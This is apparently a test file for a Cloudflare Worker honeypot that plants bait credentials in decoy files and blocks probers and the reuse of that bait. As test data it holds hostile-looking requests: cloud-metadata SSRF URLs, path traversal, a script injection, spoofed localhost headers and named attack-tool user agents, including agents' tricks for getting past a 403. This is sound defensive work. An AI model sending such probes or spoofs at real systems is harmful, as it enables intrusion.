// Each env gets its own copy of the Worker, as on Cloudflare, where the memory of one instance is
// never shared with another site. Without this a visitor flagged in one test stays flagged in the next.
let copies = 0;
const workerFor = async env => env.worker ??= (await import('./worker.js?copy=' + ++copies)).default;

const mk = (mode) => {
  const store = new Map();
  const env = {
    MODE: mode, HONEY_SECRET: 'test-secret', TARPIT_MS: '0', BLOCK_SECONDS: '3600', STRIKE_LIMIT: '3',
    ALLOW_IPS: '9.9.9.9', KV_WRITES_PER_MINUTE: '100000', KV_WRITES_PER_DAY: '100000',
    // The daily-summary marker is one more write per flag; it is off here so the older tests keep
    // counting only the writes they are about, and switched on in the summary tests.
    DAILY_SUMMARY: 'off',
    GUARD: {
      get: async k => store.get(k) ?? null,
      put: async (k, v, o) => { env.puts++; store.set(k, v); if (o && o.metadata) env.meta.set(k, o.metadata); },
      // Like Workers KV: sorted keys, pages of `pageSize`, the cursor is the next index.
      list: async ({ prefix, cursor }) => {
        env.lists++;
        const names = [...store.keys()].filter(k => k.startsWith(prefix)).sort();
        const from = parseInt(cursor || '0', 10);
        const keys = names.slice(from, from + env.pageSize).map(name => ({ name, metadata: env.meta.get(name) }));
        const done = from + env.pageSize >= names.length;
        return { keys, list_complete: done, cursor: done ? undefined : String(from + env.pageSize) };
      },
    },
    meta: new Map(), lists: 0, pageSize: 1000,
    puts: 0,
    store,
  };
  return env;
};
const ctx = { waitUntil() {} };
let originCalls = 0;
let originOverride = null;
globalThis.fetch = async (req) => {
  originCalls++;
  const p = new URL(req.url).pathname;
  const special = originOverride && originOverride(p);
  if (special) return special;
  if (p === '/staff') return new Response('no', { status: 403 });
  return new Response(p === '/' || p === '/pricing' ? 'ok' : 'nope', { status: p === '/' || p === '/pricing' ? 200 : 404 });
};
const call = async (env, path, ip, init = {}) => (await workerFor(env)).fetch(
  new Request('https://site.test' + path, { ...init, headers: { 'cf-connecting-ip': ip, ...(init.headers || {}) } }), env, ctx);

let fail = 0;
const ok = (name, cond) => { console.log((cond ? 'PASS ' : 'FAIL ') + name); if (!cond) fail++; };
const logged = [];
console.log = ((orig) => (...a) => { if (String(a[0]).startsWith('{')) logged.push(JSON.parse(a[0])); else orig(...a); })(console.log);

// Block mode
let env = mk('block');
ok('normal visitor passes', (await call(env, '/pricing', '1.1.1.1')).status === 200);
let r = await call(env, '/.env', '2.2.2.2');
const body = await r.text();
const token = /dg_live_[a-f0-9]{32}/.exec(body)?.[0];
ok('decoy returns bait with a key', r.status === 200 && !!token);
ok('prober blocked on next request', (await call(env, '/pricing', '2.2.2.2')).status === 403);
ok('other visitors unaffected', (await call(env, '/pricing', '1.1.1.1')).status === 200);
r = await call(env, '/pricing', '3.3.3.3', { headers: { authorization: 'Bearer ' + token } });
ok('planted key from a NEW address is caught', r.status === 403);
ok('that new address is now blocked', (await call(env, '/', '3.3.3.3')).status === 403);
ok('attribution recorded', JSON.parse(env.store.get('block:3.3.3.3')).reason.includes('2.2.2.2'));
r = await call(env, '/login', '4.4.4.4', { method: 'POST', body: 'key=' + token, headers: { 'content-length': String(4 + token.length) } });
ok('planted key in a POST body is caught', r.status === 403);
ok('forged key is ignored', (await call(env, '/pricing', '5.5.5.5', { headers: { 'x-api-key': 'dg_live_' + 'a'.repeat(32) } })).status === 200);
for (const p of ['/.svn/entries', '/db.sql', '/phpmyadmin']) await call(env, p, '6.6.6.6');
ok('3 scanner-style misses flag a visitor with no decoy hit', (await call(env, '/', '6.6.6.6')).status === 403);
for (const p of ['/about', '/old-page', '/typo']) await call(env, p, '7.7.7.7');
ok('ordinary 404s do not flag', (await call(env, '/', '7.7.7.7')).status === 200);
ok('allowlisted scanner passes decoys', (await call(env, '/.env', '9.9.9.9')).status === 404);
await call(env, '/.git/config', '2001:db8:1:2:aaaa::1');
ok('IPv6 neighbour in same /64 blocked', (await call(env, '/', '2001:db8:1:2:bbbb::2')).status === 403);

// Shadow mode
env = mk('shadow');
await call(env, '/.env', '2.2.2.2');
ok('shadow mode records but does not block', (await call(env, '/pricing', '2.2.2.2')).status === 200 && env.store.has('block:2.2.2.2'));

// Fail open: a broken KV or a missing secret must never break the site
env = mk('block');
env.GUARD = { get: async () => { throw new Error('KV down'); }, put: async () => { throw new Error('KV down'); } };
ok('KV outage: normal page still served', (await call(env, '/pricing', '1.1.1.1')).status === 200);
ok('KV outage: decoy path falls through to origin, no 500', (await call(env, '/.env', '2.2.2.2')).status === 404);
env = mk('block');
env.GUARD.put = async () => { throw new Error('KV write limit'); };
originCalls = 0;
r = await call(env, '/db.sql', '6.6.6.6', { method: 'POST', body: 'x=1', headers: { 'content-length': '3' } });
ok('KV write failure after origin answer: response kept, origin called once', r.status === 404 && originCalls === 1);
env = mk('block');
delete env.HONEY_SECRET;
ok('missing HONEY_SECRET: site still served', (await call(env, '/pricing', '1.1.1.1', { headers: { 'x-api-key': 'dg_live_' + 'a'.repeat(32) } })).status === 200);

// Self-named attack tools and the "not-found canary" probe
env = mk('block');
for (let i = 0; i < 3; i++) await call(env, '/pricing', '8.8.8.1', { headers: { 'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) artex-verify/1.0' } });
ok('3 requests from a self-named attack tool flag the visitor', (await call(env, '/', '8.8.8.1')).status === 403);
ok('flag reason names the tool signal', JSON.parse(env.store.get('block:8.8.8.1')).reason.includes('self-named'));
for (const ua of ['Mozilla/5.0 (spa-api-recon spider)', 'pentest-recon', 'norma/0.4'])
  await call(env, '/pricing', '8.8.8.2', { headers: { 'user-agent': ua } });
ok('helper tools of the frameworks count too', (await call(env, '/', '8.8.8.2')).status === 403);
for (const ua of ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36',
  'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)', 'curl/8.5.0', 'LaTeX-fetch/1.0 normal/2 vortex/1'])
  for (let i = 0; i < 3; i++) await call(env, '/pricing', '8.8.8.3', { headers: { 'user-agent': ua } });
ok('browsers, crawlers and curl are not treated as attack tools', (await call(env, '/', '8.8.8.3')).status === 200);
for (const p of ['/zzz-nonexistent-xyz123', '/zz-notexist-a1', '/artx-nonexistent']) await call(env, p, '8.8.8.4');
ok('not-found canary probes count as strikes', (await call(env, '/', '8.8.8.4')).status === 403);

// Localhost claims on refused requests (agents try this to get past a 403)
env = mk('block');
for (let i = 0; i < 3; i++) await call(env, '/staff', '10.1.1.1', { headers: { 'x-forwarded-for': '127.0.0.1' } });
ok('3 refused requests claiming to be localhost flag the visitor', (await call(env, '/', '10.1.1.1')).status === 403);
ok('flag reason names the localhost claim', JSON.parse(env.store.get('block:10.1.1.1')).reason.includes('localhost'));
for (const h of [{ 'x-real-ip': 'localhost' }, { forwarded: 'for="[::1]:4711"' }, { 'x-forwarded-for': '203.0.113.9, 127.0.0.1' }])
  await call(env, '/staff', '10.1.1.2', { headers: h });
ok('other spellings and headers of the localhost claim count too', (await call(env, '/', '10.1.1.2')).status === 403);
for (let i = 0; i < 4; i++) await call(env, '/staff', '10.1.1.3', { headers: { 'x-forwarded-for': '203.0.113.7, 10.0.0.12' } });
for (let i = 0; i < 4; i++) await call(env, '/staff', '10.1.1.3');
ok('ordinary proxy headers on a refused request do not flag', (await call(env, '/', '10.1.1.3')).status === 200);
for (let i = 0; i < 4; i++) await call(env, '/pricing', '10.1.1.4', { headers: { 'x-forwarded-for': '127.0.0.1' } });
ok('localhost claim on a page that is served anyway does not flag', (await call(env, '/', '10.1.1.4')).status === 200);

// Bait login: a user name and password planted next to the bait key
env = mk('block');
r = await call(env, '/.env', '12.0.0.1');
const envBait = await r.text();
const pw = /ADMIN_PASSWORD=([a-f0-9]{20})\n/.exec(envBait)?.[1];
ok('decoy .env carries a bait user name and password', !!pw && envBait.includes('ADMIN_USER=svc_deploy'));
ok('one KV record covers key and password', env.puts === 2 && env.store.get('bait:' + pw.slice(0, 12)) === '12.0.0.1');
const form = 'username=svc_deploy&password=' + pw;
r = await call(env, '/login', '12.0.0.2', { method: 'POST', body: form, headers: { 'content-length': String(form.length) } });
ok('bait password posted to a real login from a NEW address is caught', r.status === 403);
ok('bait password use is attributed to the first prober', /bait password.*12\.0\.0\.1/.test(JSON.parse(env.store.get('block:12.0.0.2')).reason));
const json = JSON.stringify({ email: 'admin@site.test', password: pw });
r = await call(env, '/api/session', '12.0.0.3', { method: 'POST', body: json, headers: { 'content-length': String(json.length), 'content-type': 'application/json' } });
ok('bait password with a different user name, as JSON, is caught', r.status === 403);
r = await call(env, '/pricing', '12.0.0.4', { headers: { authorization: 'Basic ' + btoa('svc_deploy:' + pw) } });
ok('bait password in a Basic sign-in header is caught', r.status === 403);
const wrong = pw.slice(0, 12) + (pw.endsWith('0') ? '1' : '0').repeat(8);
const noise = 'password=' + wrong + '&trace=' + 'ab12'.repeat(5) + '&sha=' + 'c'.repeat(40) + '&id=' + 'd'.repeat(32);
r = await call(env, '/login', '12.0.0.5', { method: 'POST', body: noise, headers: { 'content-length': String(noise.length) } });
ok('forged or look-alike passwords and ordinary hex ids are ignored', r.status === 404 && (await call(env, '/', '12.0.0.5')).status === 200);
r = await call(env, '/login', '12.0.0.6', { method: 'POST', body: 'password=hunter2', headers: { 'content-length': '16', authorization: 'Basic !!notbase64' } });
ok('ordinary failed login and a malformed sign-in header are left alone', r.status === 404 && (await call(env, '/', '12.0.0.6')).status === 200);
const many = Array.from({ length: 30 }, (_, i) => 'k' + i + '=' + String(i).padStart(2, '0').repeat(10)).join('&');
r = await call(env, '/search', '12.0.0.7', { method: 'POST', body: many, headers: { 'content-length': String(many.length) } });
ok('a body full of look-alike strings is passed on, not an error', r.status === 404);
r = await call(env, '/admin/login', '12.0.1.1');
ok('decoy login page carries the bait login too', /<!-- [a-z ]+: svc_deploy \/ [a-f0-9]{20} -->/.test(await r.text()));
env.BAIT_USER = 'ops-admin';
r = await call(env, '/backup.sql', '12.0.1.2');
ok('bait user name is configurable', (await r.text()).includes("'ops-admin'"));
env = mk('block');
env.store.set('tok:' + token, '2.2.2.2');
r = await call(env, '/pricing', '12.0.2.1', { headers: { 'x-api-key': token } });
ok('keys handed out by an older version are still caught and attributed', r.status === 403 && JSON.parse(env.store.get('block:12.0.2.1')).reason.includes('2.2.2.2'));
env = mk('shadow');
r = await call(env, '/.env', '12.0.3.1');
const shadowPw = /ADMIN_PASSWORD=([a-f0-9]{20})/.exec(await r.text())[1];
r = await call(env, '/login', '12.0.3.2', { method: 'POST', body: 'p=' + shadowPw, headers: { 'content-length': '22' } });
ok('shadow mode records bait password use without a 403', r.status === 401 && env.store.has('block:12.0.3.2'));

// Wider tool-name matching and the agents' own working folder in a request
env = mk('block');
for (const ua of ['artexbot/1.0', 'Mozilla/5.0 (compatible; art3x-probe)', 'a4tex%2Dverify'])
  await call(env, '/pricing', '13.0.0.1', { headers: { 'user-agent': ua } });
ok('tool names without a separator, disguised or URL-encoded count', (await call(env, '/', '13.0.0.1')).status === 403);
for (const ua of ['Klartext-Reader/2.0', 'Smartext/1.1 (cartex; partexpo)', 'Mozilla/5.0 100%'])
  for (let i = 0; i < 3; i++) await call(env, '/pricing', '13.0.0.2', { headers: { 'user-agent': ua } });
ok('words that merely contain the tool name are not hits', (await call(env, '/', '13.0.0.2')).status === 200);
for (const p of ['/download?file=/opt/artex/task.json', '/pricing?next=%2Fopt%2Fartex%2Fnotes', '/static/..%2f..%2fopt/ARTEX/x'])
  await call(env, p, '13.0.0.3');
ok("requests naming the agents' working folder count as strikes", (await call(env, '/', '13.0.0.3')).status === 403);
for (let i = 0; i < 4; i++) await call(env, '/pricing?file=/opt/app/readme&q=artexhibition', '13.0.0.4');
ok('ordinary /opt paths and look-alike words in a URL do not flag', (await call(env, '/', '13.0.0.4')).status === 200);

// KV write budget. The clock is pinned so the per-minute and per-day counters start from zero.
const realNow = Date.now;
let clock = Date.UTC(2031, 0, 1, 12, 0, 0);
Date.now = () => clock;
env = mk('block');
env.KV_WRITES_PER_MINUTE = '4';
for (let i = 0; i < 40; i++) await call(env, '/.env', '11.0.0.' + i);
ok('a flood of decoy hits writes to KV no more than the per-minute cap', env.puts === 4);
ok('over budget, a prober is still blocked from memory', (await call(env, '/pricing', '11.0.0.39')).status === 403 && !env.store.has('block:11.0.0.39'));
r = await call(env, '/.env', '11.0.1.1');
const memToken = /dg_live_[a-f0-9]{32}/.exec(await r.text())?.[0];
r = await call(env, '/pricing', '11.0.1.2', { headers: { 'x-api-key': memToken } });
ok('over budget, a planted key is still caught and attributed', r.status === 403 && !env.store.has('bait:' + memToken.slice(8, 20)));
for (const p of ['/.svn/entries', '/db.sql', '/phpmyadmin']) await call(env, p, '11.0.1.3');
ok('over budget, strikes are still counted', (await call(env, '/', '11.0.1.3')).status === 403);
ok('over budget, ordinary visitors are unaffected', (await call(env, '/pricing', '11.0.1.4')).status === 200);
clock += 60000;
await call(env, '/.env', '11.0.2.1');
ok('the budget refills in the next minute', env.puts === 6 && env.store.has('block:11.0.2.1'));
clock += 600000;
env = mk('block');
env.KV_WRITES_PER_MINUTE = '4';
for (let i = 0; i < 9; i++) await call(env, i % 3 ? '/db.sql' : '/x.bak', '11.1.0.' + i);
ok('strike counters stop at half the budget, leaving room for flags', env.puts === 2);
await call(env, '/.env', '11.1.1.1');
ok('a flag still reaches KV after strike counters were cut off', env.store.has('block:11.1.1.1'));
clock += 86400000;
env = mk('block');
env.KV_WRITES_PER_DAY = '3';
for (let i = 0; i < 5; i++) { await call(env, '/.env', '11.2.0.' + i); clock += 60000; }
ok('the per-day cap holds across minutes', env.puts === 3);
clock += 86400000;
env = mk('block');
env.GUARD.put = async () => { throw new Error('KV daily limit exceeded'); };
r = await call(env, '/.env', '11.3.0.1');
ok('KV write refused: decoy is still served', r.status === 200 && /dg_live_/.test(await r.text()));
ok('KV write refused: prober is blocked from memory', (await call(env, '/pricing', '11.3.0.1')).status === 403);
clock += 3600001;
ok('a block kept in memory expires on time', (await call(env, '/pricing', '11.3.0.1')).status === 200);
Date.now = realNow;

// Honey hints: decoy paths advertised in robots.txt and in a link people cannot see
const robotsLines = (text) => text.split('\n').filter(l => l.startsWith('Disallow: ')).map(l => l.slice(10));
env = mk('block');
r = await call(env, '/robots.txt', '12.0.0.1');
let robots = await r.text();
ok('site without robots.txt gets one listing the honey paths', r.status === 200 &&
  r.headers.get('content-type').startsWith('text/plain') && robots.startsWith('User-agent: *\n') &&
  robotsLines(robots).join() === '/internal/admin,/backup.sql,/api/v1/admin/keys');
ok('reading robots.txt flags nobody', (await call(env, '/pricing', '12.0.0.1')).status === 200 && env.puts === 0);
r = await call(env, '/api/v1/admin/keys', '12.0.0.2');
ok('following a robots.txt honey path serves bait', r.status === 200 && /dg_live_/.test(await r.text()));
ok('and blocks the visitor', (await call(env, '/pricing', '12.0.0.2')).status === 403);
ok('the alert says the path came from robots.txt or a hidden link',
  JSON.parse(env.store.get('block:12.0.0.2')).reason.includes('robots.txt'));
originOverride = (p) => p === '/robots.txt' ? new Response('User-agent: *\nDisallow: /cart\nSitemap: https://site.test/sitemap.xml\n',
  { headers: { 'content-type': 'text/plain', 'content-length': '70', etag: '"abc"', 'cache-control': 'max-age=60' } }) : null;
r = await call(env, '/robots.txt', '12.0.0.1');
robots = await r.text();
ok('an existing robots.txt is kept and extended', robots.startsWith('User-agent: *\nDisallow: /cart\nSitemap:') &&
  robotsLines(robots).join() === '/cart,/internal/admin,/backup.sql,/api/v1/admin/keys');
ok('its other headers survive, stale length and etag do not', r.headers.get('cache-control') === 'max-age=60' &&
  !r.headers.has('content-length') && !r.headers.has('etag'));
ok('HEAD robots.txt is left alone', (await (await call(env, '/robots.txt', '12.0.0.1', { method: 'HEAD' })).text()).includes('/internal') === false);
originOverride = (p) => p === '/robots.txt' ? new Response('<html>soft 404</html>', { headers: { 'content-type': 'text/html' } }) : null;
ok('an HTML answer on /robots.txt is left alone', (await (await call(env, '/robots.txt', '12.0.0.1')).text()) === '<html>soft 404</html>');
originOverride = (p) => p === '/robots.txt' ? new Response('down', { status: 503 }) : null;
ok('an origin error on /robots.txt is passed through', (await call(env, '/robots.txt', '12.0.0.1')).status === 503);
originOverride = null;
env = mk('block');
env.HONEY_PATHS = '/Staff-Portal/, /old-crm ,bad path,/x"><script>,/';
r = await call(env, '/robots.txt', '12.0.1.1');
ok('own honey paths are used, unsafe or malformed ones dropped', robotsLines(await r.text()).join() === '/staff-portal,/old-crm');
r = await call(env, '/staff-portal', '12.0.1.2');
ok('an own honey path becomes a decoy with bait', r.status === 200 && /dg_live_/.test(await r.text()));
ok('default honey paths not in the own list are still ordinary decoys', (await call(env, '/backup.sql', '12.0.1.3')).status === 200);
env = mk('block');
env.HONEY_HINTS = 'off';
env.HONEY_PATHS = '/staff-portal';
ok('hints off: robots.txt untouched', (await call(env, '/robots.txt', '12.0.2.1')).status === 404);
ok('hints off: own honey path is not a decoy', (await call(env, '/staff-portal', '12.0.2.2')).status === 404 &&
  (await call(env, '/pricing', '12.0.2.2')).status === 200);

// Hidden link. HTMLRewriter exists only inside Workers, so a small stand-in records what is added.
const page = () => new Response('<html><body><h1>Shop</h1></body></html>', { headers: { 'content-type': 'text/html; charset=utf-8' } });
originOverride = (p) => p === '/shop' ? page() : p === '/data.json' ? new Response('{}', { headers: { 'content-type': 'application/json' } }) : null;
env = mk('block');
env.HONEY_HINTS = 'all';
ok('no HTMLRewriter available: page served unchanged', (await (await call(env, '/shop', '12.1.0.1')).text()) === '<html><body><h1>Shop</h1></body></html>');
globalThis.HTMLRewriter = class {
  on(selector, handler) { this.selector = selector; this.handler = handler; return this; }
  transform(res) {
    let added = '';
    this.handler.element({ append: (html, opts) => { added += opts?.html ? html : ''; } });
    return new Response(res.body.pipeThrough(new TextDecoderStream()).pipeThrough(new TransformStream({
      transform: (chunk, c) => c.enqueue(chunk.replace('</' + this.selector + '>', added + '</' + this.selector + '>')),
    })).pipeThrough(new TextEncoderStream()), res);
  }
};
r = await call(env, '/shop', '12.1.0.1');
let html = await r.text();
ok('"all" mode adds one hidden link to the first honey path',
  html.includes('<a href="/internal/admin" hidden rel="nofollow" tabindex="-1" aria-hidden="true">Admin</a></body>') &&
  html.split('<a ').length === 2);
ok('non-HTML answers get no link', (await (await call(env, '/data.json', '12.1.0.1')).text()) === '{}');
ok('error pages get no link', !(await (await call(env, '/missing', '12.1.0.1')).text()).includes('<a '));
env.HONEY_HINTS = 'robots';
ok('default mode never touches pages', (await (await call(env, '/shop', '12.1.0.1')).text()) === '<html><body><h1>Shop</h1></body></html>');
env.HONEY_HINTS = 'all';
globalThis.HTMLRewriter = class { on() { throw new Error('rewriter broke'); } };
ok('a failing rewrite still serves the page', (await (await call(env, '/shop', '12.1.0.1')).text()).includes('<h1>Shop</h1>'));
delete globalThis.HTMLRewriter;
originOverride = null;

// URLs pointing at a cloud metadata service (a fetch-this-for-me attempt) count as strikes
env = mk('block');
for (const q of ['/preview?url=http://169.254.169.254/latest/meta-data/', '/pricing?u=http%3A%2F%2F0xA9FEA9FE%2F', '/fetch?target=http://2852039166/'])
  await call(env, q, '13.0.0.1');
ok('3 metadata-address URLs flag, plain or disguised, whatever the origin answers', (await call(env, '/', '13.0.0.1')).status === 403 &&
  JSON.parse(env.store.get('block:13.0.0.1')).reason.includes('metadata'));
await call(env, '/search?q=169.254.169.254', '13.0.0.2');
ok('a single mention does not flag', (await call(env, '/', '13.0.0.2')).status === 200);
for (const q of ['/pricing?id=2852039166123', '/pricing?ip=169.254.1.1', '/pricing?v=10.169.254.16'])
  await call(env, q, '13.0.0.3');
ok('look-alike numbers and other addresses are not strikes', !env.store.has('strikes:13.0.0.3'));
for (let i = 0; i < 3; i++) await call(env, '/pricing', '13.0.0.4', { headers: { 'user-agent': 'AntiFox-worker/1.2' } });
ok('a fork that names itself is counted like its parent', (await call(env, '/', '13.0.0.4')).status === 403);

// Stronger identity: network (ASN) + client fingerprint, for visitors that rotate addresses
const callCf = async (env, path, ip, cf, headers = {}) => {
  const req = new Request('https://site.test' + path, { headers: { 'cf-connecting-ip': ip, ...headers } });
  Object.defineProperty(req, 'cf', { value: cf });
  return (await workerFor(env)).fetch(req, env, ctx);
};
const curl = { 'user-agent': 'curl/8.5.0', accept: '*/*' };
const tls = { tlsVersion: 'TLSv1.3', tlsCipher: 'AEAD-AES256-GCM-SHA384', httpProtocol: 'HTTP/2' };
env = mk('block');
for (const p of ['/.svn/entries', '/db.sql', '/phpmyadmin']) await callCf(env, p, '14.0.0.1', { asn: 64501, ...tls }, curl);
ok('flag records a fingerprint when the network is known', /^[a-f0-9]{16}$/.test(JSON.parse(env.store.get('block:14.0.0.1')).fingerprint));
ok('fingerprint is not blocked on its own', (await callCf(env, '/pricing', '14.0.0.2', { asn: 64501, ...tls }, curl)).status === 200);
await callCf(env, '/old.zip', '14.0.0.2', { asn: 64501, ...tls }, curl);
ok('one strike from the same client at a new address flags at once', (await callCf(env, '/', '14.0.0.2', { asn: 64501, ...tls }, curl)).status === 403 &&
  JSON.parse(env.store.get('block:14.0.0.2')).reason.includes('14.0.0.1'));
await callCf(env, '/old.zip', '14.0.0.3', { asn: 64999, ...tls }, curl);
ok('same client on another network is not linked', (await callCf(env, '/', '14.0.0.3', { asn: 64999, ...tls }, curl)).status === 200);
await callCf(env, '/old.zip', '14.0.0.4', { asn: 64501, ...tls }, { ...curl, 'user-agent': 'Mozilla/5.0' });
ok('another client on the same network is not linked', (await callCf(env, '/', '14.0.0.4', { asn: 64501, ...tls }, { ...curl, 'user-agent': 'Mozilla/5.0' })).status === 200);
await callCf(env, '/old.zip', '14.0.0.5', { asn: 64501, ...tls, tlsCipher: 'OTHER' }, curl);
ok('different TLS settings are not linked', (await callCf(env, '/', '14.0.0.5', { asn: 64501, ...tls, tlsCipher: 'OTHER' }, curl)).status === 200);
await callCf(env, '/old.zip', '14.0.0.6', { asn: 64501, ...tls }, { ...curl, cookie: 'a=1', referer: 'https://x.test/', 'x-forwarded-for': '8.8.8.8' });
ok('per-request headers (cookie, referer, forwarded-for) do not change the fingerprint', (await callCf(env, '/', '14.0.0.6', { asn: 64501, ...tls }, curl)).status === 403);

env = mk('block');
const paths = ['/a.sql', '/b.bak', '/c.zip', '/d.pem', '/e.key', '/f.log'];
for (let i = 0; i < 5; i++) await callCf(env, paths[i], '15.0.0.' + (i + 1), { asn: 64502, ...tls }, curl);
ok('5 strikes over 5 addresses do not flag yet', ![1, 2, 3, 4, 5].some(i => env.store.has('block:15.0.0.' + i)));
await callCf(env, paths[5], '15.0.0.6', { asn: 64502, ...tls }, curl);
ok('6th strike from one client spread over addresses flags the sender', (await callCf(env, '/', '15.0.0.6', { asn: 64502, ...tls }, curl)).status === 403 &&
  JSON.parse(env.store.get('block:15.0.0.6')).reason.includes('several addresses'));
ok('earlier addresses stay unflagged until they strike again', (await callCf(env, '/', '15.0.0.1', { asn: 64502, ...tls }, curl)).status === 200);
await callCf(env, '/g.sql', '15.0.0.1', { asn: 64502, ...tls }, curl);
ok('and are flagged on their next strike', (await callCf(env, '/', '15.0.0.1', { asn: 64502, ...tls }, curl)).status === 403);
for (let i = 0; i < 8; i++) await callCf(env, '/pricing', '15.0.1.' + i, { asn: 64503, ...tls }, curl);
for (let i = 0; i < 8; i++) await callCf(env, '/typo-' + i, '15.0.2.' + i, { asn: 64503, ...tls }, curl);
ok('ordinary pages and ordinary 404s from one client over many addresses never flag',
  ![...env.store.keys()].some(k => k.startsWith('block:15.0.1.') || k.startsWith('block:15.0.2.')));

env = mk('block');
let before = env.puts;
await callCf(env, '/.env', '16.0.0.1', { asn: 64504, ...tls }, curl);
ok('a decoy hit with a known network costs three writes', env.puts - before === 3);
await callCf(env, '/x.sql', '16.0.0.2', { asn: 64504, ...tls }, curl);
ok('decoy hit then one strike from the same client elsewhere flags', env.store.has('block:16.0.0.2'));

env = mk('block');
env.IDENTITY = 'off';
for (const p of ['/.svn/entries', '/db.sql', '/phpmyadmin']) await callCf(env, p, '17.0.0.1', { asn: 64505, ...tls }, curl);
await callCf(env, '/old.zip', '17.0.0.2', { asn: 64505, ...tls }, curl);
ok('IDENTITY=off: no fingerprint stored, no linking', !JSON.parse(env.store.get('block:17.0.0.1')).fingerprint &&
  ![...env.store.keys()].some(k => k.startsWith('fp:')) && !env.store.has('block:17.0.0.2'));

env = mk('block');
for (const p of ['/.svn/entries', '/db.sql', '/phpmyadmin']) await call(env, p, '18.0.0.1', { headers: curl });
ok('unknown network: works as before, no fingerprint', env.store.has('block:18.0.0.1') && ![...env.store.keys()].some(k => k.startsWith('fp:')));

env = mk('block');
env.GUARD.get = async k => { if (k.startsWith('fp:')) throw new Error('kv down'); return env.store.get(k) ?? null; };
originCalls = 0;
r = await callCf(env, '/old.zip', '19.0.0.1', { asn: 64506, ...tls }, curl);
ok('a failing fingerprint lookup fails open', r.status === 404 && originCalls === 1);

// Bait that does not look like bait: per-visitor cloud key id and secret, AI-provider key
env = mk('block');
r = await call(env, '/.aws/credentials', '30.0.0.1');
const aws1 = await r.text();
const awsId = /aws_access_key_id = (AKIA[A-Z2-7]{16})\n/.exec(aws1)?.[1];
const awsSecret = /aws_secret_access_key = ([A-Za-z0-9]{40})\n/.exec(aws1)?.[1];
ok('cloud decoy has a key id and a 40-character secret in the usual shape', !!awsId && !!awsSecret);
ok('cloud decoy shows no documentation example and no fixed bait prefix',
  !aws1.includes('EXAMPLE') && !aws1.includes('dg_live_'));
const aws2 = await (await call(env, '/.aws/credentials', '30.0.0.2')).text();
ok('key id and secret differ for every visitor',
  !aws2.includes(awsId) && !aws2.includes(awsSecret) && /AKIA[A-Z2-7]{16}/.test(aws2));
r = await call(env, '/api/login', '30.0.0.3', { method: 'POST', body: 'secret=' + awsSecret,
  headers: { 'content-length': String(7 + awsSecret.length) } });
ok('planted cloud secret from a new address is caught', r.status === 403);
ok('and names the visitor who first received it',
  JSON.parse(env.store.get('block:30.0.0.3')).reason.includes('30.0.0.1'));
r = await call(env, '/pricing?key=' + awsSecret, '30.0.0.4');
ok('planted cloud secret in a query string is caught', r.status === 403);
const swap = c => (c === 'A' ? 'B' : 'A');
const forged = awsSecret.slice(0, 39) + swap(awsSecret[39]);
r = await call(env, '/pricing', '30.0.0.5', { headers: { 'x-api-key': forged } });
ok('a look-alike 40-character secret is ignored', r.status === 200 && !env.store.has('block:30.0.0.5'));
r = await call(env, '/pricing', '30.0.0.6', { headers: { cookie: 'sid=' + 'Q'.repeat(40) + '; t=' + 'x'.repeat(41) + '; bad=' + '/'.repeat(40) } });
ok('ordinary long cookie values are ignored', r.status === 200 && !env.store.has('block:30.0.0.6'));
const envFile = await (await call(env, '/.env', '30.0.0.7')).text();
const aiKey = /OPENAI_API_KEY=(sk-proj-[A-Za-z0-9]{40})\n/.exec(envFile)?.[1];
ok('.env decoy carries an AI-provider key', !!aiKey);
r = await call(env, '/v1/models', '30.0.0.8', { headers: { authorization: 'Bearer ' + aiKey } });
ok('planted AI-provider key from a new address is caught', r.status === 403 &&
  JSON.parse(env.store.get('block:30.0.0.8')).reason.includes('30.0.0.7'));
ok('.env decoy still carries the classic key and the bait login',
  /dg_live_[a-f0-9]{32}/.test(envFile) && /ADMIN_PASSWORD=[a-f0-9]{20}\n/.test(envFile));
let plain = true;
for (let i = 0; i < 30; i++) {
  const t = await (await call(env, '/.aws/credentials', '31.0.0.' + i)).text();
  if (!/aws_secret_access_key = [A-Za-z0-9]{40}\n/.test(t)) plain = false;
}
ok('cloud secrets never contain characters that change in a URL or form', plain);

// Git HEAD decoy
env = mk('block');
let before2 = env.puts;
r = await call(env, '/.git/HEAD', '32.0.0.1');
ok('/.git/HEAD answers like a real repository', r.status === 200 && (await r.text()) === 'ref: refs/heads/main\n');
ok('and flags the prober at once', (await call(env, '/pricing', '32.0.0.1')).status === 403);
ok('and stores no bait record (one write, not two)', env.puts - before2 === 1 &&
  ![...env.store.keys()].some(k => k.startsWith('bait:')));
originCalls = 0;
r = await call(env, '/.git/HEAD', '9.9.9.9');
ok('allowlisted scanner still reaches the origin for /.git/HEAD', r.status === 404 && originCalls === 1);
env = mk('shadow');
r = await call(env, '/.git/head', '32.0.0.2');
ok('shadow mode: Git HEAD decoy recorded, visitor not blocked',
  r.status === 200 && env.store.has('block:32.0.0.2') && (await call(env, '/pricing', '32.0.0.2')).status === 200);
env = mk('block');
env.GUARD.put = async () => { throw new Error('kv down'); };
r = await call(env, '/.aws/credentials', '33.0.0.1');
ok('cloud decoy still answers when KV writes fail', r.status === 200 && /AKIA[A-Z2-7]{16}/.test(await r.text()));

// More Git tripwires: the other files of an exposed Git folder, all naming the same commit
env = mk('block');
r = await call(env, '/.git/refs/heads/main', '34.0.0.1');
const commit = (await r.text()).trim();
ok('/.git/refs/heads/main answers with a commit id', r.status === 200 && /^[a-f0-9]{40}$/.test(commit));
ok('branch file flags the visitor', (await call(env, '/pricing', '34.0.0.1')).status === 403);
ok('branch file stores no bait record (one write)', env.puts === 1 && ![...env.store.keys()].some(k => k.startsWith('bait:')));
r = await call(env, '/.git/packed-refs', '34.0.0.2');
let text = await r.text();
ok('/.git/packed-refs names the same commit', r.status === 200 && text.includes(commit + ' refs/remotes/origin/main'));
r = await call(env, '/.git/logs/HEAD', '34.0.0.3');
text = await r.text();
ok('/.git/logs/HEAD names the same commit, in reflog form',
  r.status === 200 && new RegExp('^0{40} ' + commit + ' .+ \\d{10} \\+0000\\tclone: from ').test(text));
ok('reflog decoy flags the visitor', (await call(env, '/pricing', '34.0.0.3')).status === 403);
r = await call(env, '/.git/ORIG_HEAD', '34.0.0.4');
ok('/.git/ORIG_HEAD names the same commit', (await r.text()).trim() === commit);
r = await call(env, '/.git/logs/refs/heads/main', '34.0.0.5');
ok('branch reflog names the same commit', (await r.text()).includes(commit));
